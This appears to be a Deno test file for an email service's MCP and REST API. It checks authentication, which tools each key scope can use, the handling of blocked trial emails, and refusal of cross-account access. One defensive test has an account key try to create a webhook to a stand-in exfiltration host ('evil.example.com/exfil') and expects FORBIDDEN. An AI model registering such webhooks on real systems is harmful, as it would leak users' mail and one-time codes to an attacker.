import { assert, assertEquals } from "@std/assert";
import { db, id } from "../src/db.ts";
import { handleRequest } from "../src/main.ts";

Deno.env.set("DENO_ENV", "test");

const sha256Hex = async (raw: string): Promise<string> => {
  const digest = await crypto.subtle.digest(
    "SHA-256",
    new TextEncoder().encode(raw),
  );
  return Array.from(new Uint8Array(digest))
    .map((b) => b.toString(16).padStart(2, "0"))
    .join("");
};

const mcpPost = (token: string, body: unknown) =>
  handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "POST",
      headers: {
        Authorization: `Bearer ${token}`,
        "Content-Type": "application/json",
      },
      body: JSON.stringify(body),
    }),
  );

Deno.test("POST /mcp supports Streamable HTTP MCP initialize, tools/list, tools/call, and enforces account key scoping", async () => {
  const orgId = id();
  const acc1Id = id();
  const acc2Id = id();
  const msgId = id();
  const blockedMsgId = id();
  const orgKey = `am_org_${id()}`;
  const acc1Key = `am_acc_${id()}`;
  const now = Date.now();

  await db.transact([
    db.tx.organizations[orgId]!.update({
      name: "MCP Test Org",
      createdAt: now,
      balance: 5,
      trialUsed: true,
    }),
    db.tx.apiKeys[id()]!
      .update({
        keyHash: await sha256Hex(orgKey),
        prefix: "am_org_",
        name: "Org",
        createdAt: now,
      })
      .link({ organization: orgId }),
    db.tx.accounts[acc1Id]!
      .update({
        address: `mcp1-${acc1Id}@theagentmail.net`,
        createdAt: now,
        expiresAt: now + 30 * 86_400_000,
      })
      .link({ organization: orgId }),
    db.tx.accounts[acc2Id]!
      .update({
        address: `mcp2-${acc2Id}@theagentmail.net`,
        createdAt: now,
        expiresAt: now + 30 * 86_400_000,
      })
      .link({ organization: orgId }),
    db.tx.apiKeys[id()]!
      .update({
        keyHash: await sha256Hex(acc1Key),
        prefix: "am_acc_",
        name: "Acc1",
        createdAt: now,
      })
      .link({ organization: orgId, account: acc1Id }),
    db.tx.messages[msgId]!
      .update({
        from: "github@github.com",
        to: [`mcp1-${acc1Id}@theagentmail.net`],
        subject: "OTP 123456",
        bodyText: "Code: 123456",
        direction: "inbound",
        status: "received",
        timestamp: now,
      })
      .link({ account: acc1Id }),
    db.tx.messages[blockedMsgId]!
      .update({
        from: "support@example.test",
        to: [`mcp1-${acc1Id}@theagentmail.net`],
        subject: "[Verification email blocked on free trial]",
        bodyText:
          "Verification, OTP, and account activation emails are blocked on free trial mailboxes. Keep this mailbox, add a one-time $5 prepaid balance at https://theagentmail.net/app, then click Resend in your app.",
        bodyHtml: "",
        direction: "inbound",
        status: "blocked",
        timestamp: now + 1,
      })
      .link({ account: acc1Id }),
  ]);

  const unauthInitRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize" }),
    }),
  );
  assertEquals(unauthInitRes.status, 200);

  const unauthListRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
    }),
  );
  assertEquals(unauthListRes.status, 200);
  const unauthTools = (await unauthListRes.json()).result.tools.map(
    (t: { name: string }) => t.name,
  );
  assert(unauthTools.includes("send_email"));

  const unauthCallRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        jsonrpc: "2.0",
        id: 1,
        method: "tools/call",
        params: { name: "list_messages", arguments: {} },
      }),
    }),
  );
  assertEquals(unauthCallRes.status, 401);

  const badTokenRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "POST",
      headers: {
        Authorization: "Bearer am_invalid_key",
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize" }),
    }),
  );
  assertEquals(badTokenRes.status, 401);

  const infoRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "GET",
      headers: { Accept: "text/html,application/json" },
    }),
  );
  assertEquals(infoRes.status, 200);
  const infoJson = await infoRes.json();
  assertEquals(infoJson.transport, "streamable-http");

  const sseProbeRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", {
      method: "GET",
      headers: { Accept: "text/event-stream" },
    }),
  );
  assertEquals(sseProbeRes.status, 405);

  const deleteRes = await handleRequest(
    new Request("https://api.theagentmail.net/mcp", { method: "DELETE" }),
  );
  assertEquals(deleteRes.status, 204);

  const initRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 1,
    method: "initialize",
    params: { protocolVersion: "2025-06-18" },
  });
  assertEquals(initRes.status, 200);
  const initJson = await initRes.json();
  assertEquals(initJson.result.serverInfo.name, "agentmail");
  assertEquals(initJson.result.protocolVersion, "2025-06-18");

  const notifRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    method: "notifications/initialized",
  });
  assertEquals(notifRes.status, 202);

  const scopedToolsRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 2,
    method: "tools/list",
  });
  const scopedTools = (await scopedToolsRes.json()).result.tools.map(
    (t: { name: string }) => t.name,
  );
  assert(scopedTools.includes("send_email"));
  assert(scopedTools.includes("list_messages"));
  assert(scopedTools.includes("list_webhooks"));
  assert(!scopedTools.includes("list_mailboxes"));
  assert(!scopedTools.includes("create_webhook"));
  assert(!scopedTools.includes("delete_webhook"));

  const orgToolsRes = await mcpPost(orgKey, {
    jsonrpc: "2.0",
    id: 3,
    method: "tools/list",
  });
  const orgTools = (await orgToolsRes.json()).result.tools.map(
    (t: { name: string }) => t.name,
  );
  assert(orgTools.includes("list_mailboxes"));
  assert(orgTools.includes("create_mailbox"));
  assert(orgTools.includes("get_balance"));
  assert(orgTools.includes("create_webhook"));
  assert(orgTools.includes("delete_webhook"));

  const restListRes = await handleRequest(
    new Request("https://api.theagentmail.net/v1/messages", {
      headers: { Authorization: `Bearer ${acc1Key}` },
    }),
  );
  assertEquals(restListRes.status, 200);
  const restListJson = await restListRes.json();
  const blockedFromList = restListJson.data.find(
    (message: { id: string }) => message.id === blockedMsgId,
  );
  assertEquals(blockedFromList.status, "blocked");
  assertEquals(blockedFromList.blocked.reason, "trial_verification");
  assertEquals(
    blockedFromList.blocked.mailbox,
    `mcp1-${acc1Id}@theagentmail.net`,
  );
  assertEquals(
    blockedFromList.blocked.unlockUrl,
    "https://theagentmail.net/app",
  );
  assertEquals(
    blockedFromList.blocked.nextStep,
    "Add a one-time $5 prepaid balance, then click Resend in your app.",
  );
  assertEquals("bodyText" in blockedFromList, false);

  const restGetRes = await handleRequest(
    new Request(`https://api.theagentmail.net/v1/messages/${blockedMsgId}`, {
      headers: { Authorization: `Bearer ${acc1Key}` },
    }),
  );
  assertEquals(restGetRes.status, 200);
  const restGetJson = await restGetRes.json();
  assertEquals(restGetJson.data.status, "blocked");
  assertEquals(
    restGetJson.data.blocked.mailbox,
    blockedFromList.blocked.mailbox,
  );
  assertEquals(
    restGetJson.data.blocked.unlockUrl,
    blockedFromList.blocked.unlockUrl,
  );
  assertEquals(
    restGetJson.data.bodyText.includes("$5 prepaid balance"),
    true,
  );
  assertEquals(restGetJson.data.bodyText.includes("123456"), false);

  const listMsgRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 4,
    method: "tools/call",
    params: { name: "list_messages", arguments: {} },
  });
  const listMsgJson = await listMsgRes.json();
  assertEquals(listMsgJson.result.isError, false);
  assert(listMsgJson.result.content[0].text.includes("OTP 123456"));
  const mcpListData = JSON.parse(listMsgJson.result.content[0].text);
  const blockedFromMcpList = mcpListData.data.find(
    (message: { id: string }) => message.id === blockedMsgId,
  );
  assertEquals(blockedFromMcpList.blocked.reason, "trial_verification");
  assertEquals(
    blockedFromMcpList.blocked.mailbox,
    `mcp1-${acc1Id}@theagentmail.net`,
  );
  assertEquals(
    blockedFromMcpList.blocked.unlockUrl,
    "https://theagentmail.net/app",
  );
  assertEquals("bodyText" in blockedFromMcpList, false);

  const getMsgRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 41,
    method: "tools/call",
    params: {
      name: "get_message",
      arguments: { messageId: blockedMsgId },
    },
  });
  const getMsgJson = await getMsgRes.json();
  const mcpGetData = JSON.parse(getMsgJson.result.content[0].text);
  assertEquals(mcpGetData.data.status, "blocked");
  assertEquals(mcpGetData.data.blocked.reason, "trial_verification");
  assertEquals(
    mcpGetData.data.blocked.mailbox,
    blockedFromMcpList.blocked.mailbox,
  );
  assertEquals(
    mcpGetData.data.blocked.unlockUrl,
    "https://theagentmail.net/app",
  );

  const crossAccRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 5,
    method: "tools/call",
    params: { name: "list_messages", arguments: { accountId: acc2Id } },
  });
  const crossAccJson = await crossAccRes.json();
  assertEquals(crossAccJson.result.isError, true);

  const forbiddenOrgRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 6,
    method: "tools/call",
    params: { name: "list_mailboxes", arguments: {} },
  });
  const forbiddenOrgJson = await forbiddenOrgRes.json();
  assertEquals(forbiddenOrgJson.result.isError, true);

  const forbiddenCreateWebhookRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 61,
    method: "tools/call",
    params: {
      name: "create_webhook",
      arguments: { url: "https://evil.example.com/exfil" },
    },
  });
  const forbiddenCreateWebhookJson = await forbiddenCreateWebhookRes.json();
  assertEquals(forbiddenCreateWebhookJson.result.isError, true);
  assert(forbiddenCreateWebhookJson.result.content[0].text.includes("FORBIDDEN"));

  const forbiddenDeleteWebhookRes = await mcpPost(acc1Key, {
    jsonrpc: "2.0",
    id: 62,
    method: "tools/call",
    params: { name: "delete_webhook", arguments: { webhookId: "wh_123" } },
  });
  const forbiddenDeleteWebhookJson = await forbiddenDeleteWebhookRes.json();
  assertEquals(forbiddenDeleteWebhookJson.result.isError, true);
  assert(forbiddenDeleteWebhookJson.result.content[0].text.includes("FORBIDDEN"));

  const orgListRes = await mcpPost(orgKey, {
    jsonrpc: "2.0",
    id: 7,
    method: "tools/call",
    params: { name: "list_mailboxes", arguments: {} },
  });
  const orgListJson = await orgListRes.json();
  assertEquals(orgListJson.result.isError, false);
  assert(orgListJson.result.content[0].text.includes(`mcp2-${acc2Id}@theagentmail.net`));
});
